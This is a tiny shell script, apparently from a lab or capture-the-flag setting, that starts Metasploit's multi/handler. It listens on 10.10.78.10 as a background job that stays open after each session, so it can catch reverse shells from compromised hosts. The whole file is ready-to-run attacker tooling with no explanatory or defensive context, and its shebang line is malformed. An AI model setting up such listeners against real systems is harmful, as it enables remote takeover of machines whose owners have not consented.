#/usr/bin/sh

msfconsole -q -x "use exploit/multi/handler;set LHOST 10.10.78.10;set ExitOnSession false;run -j"